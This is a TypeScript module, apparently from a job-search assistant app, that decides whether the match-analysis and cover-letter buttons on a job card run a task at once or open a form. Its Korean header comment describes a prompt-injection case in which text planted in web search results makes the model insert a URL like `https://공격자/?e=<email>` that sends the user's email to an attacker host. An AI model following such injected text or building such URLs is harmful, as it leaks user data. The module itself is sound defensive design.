/**
 * 공고 카드의 [적합도 분석] · [커버레터] 가 무엇을 할지
 * ------------------------------------------------------------------
 * 공고 검색 카드의 주소는 모델이 웹 검색 결과에서 고른 값입니다. 검색 결과에 섞인 글(프롬프트 인젝션)이
 * `https://공격자/?e=<이메일>` 같은 주소를 카드에 넣을 수 있어서, 그 주소를 곧바로 작업으로 보내면 사용자가
 * 주소를 보지 못한 채 한 번 누르는 것으로 서버가 그 주소에 요청을 보냅니다.
 *
 * 그래서 서버가 공급자 보드 API 로 게시 중임을 확인한 주소(`linkStatus: 'live'`)만 곧바로 돌리고,
 * 그 밖의 주소는 공고 양식의 링크 탭에 채워 보여 줍니다. 사용자가 주소를 보고 직접 보냅니다.
 * 주소가 없거나 http(s) 가 아니면 서버가 읽을 수 없으니 붙여넣기 탭으로 엽니다.
 */

import { isSafeUrl } from '@/lib/url-utils';
import type { JobSearchResult, TaskRequest } from '@/lib/types';

export type JobCardMode = 'match' | 'cover';

export type JobCardAction =
  | { type: 'run'; task: TaskRequest }
  | {
      type: 'form';
      mode: JobCardMode;
      tab: 'link' | 'paste';
      company: string;
      role: string;
      /** 링크 탭에 채울 주소 (확인하지 못한 주소일 때만) */
      url?: string;
      /** 양식 위에 "AI가 찾은 링크입니다" 한 줄을 보일지 */
      confirmLink: boolean;
    };

export function jobCardAction(
  job: Pick<JobSearchResult, 'url' | 'company' | 'position' | 'linkStatus'>,
  mode: JobCardMode,
): JobCardAction {
  const url = typeof job.url === 'string' && isSafeUrl(job.url) ? job.url.trim() : '';
  const company = job.company ?? '';
  const role = job.position ?? '';

  if (!url) return { type: 'form', mode, tab: 'paste', company, role, confirmLink: false };
  if (job.linkStatus !== 'live') return { type: 'form', mode, tab: 'link', company, role, url, confirmLink: true };

  const posting = { url, ...(company ? { company } : {}), ...(role ? { role } : {}) };
  return {
    type: 'run',
    task: mode === 'match' ? { kind: 'match', posting } : { kind: 'cover_letter', posting, tone: 'concise', length: 'standard' },
  };
}
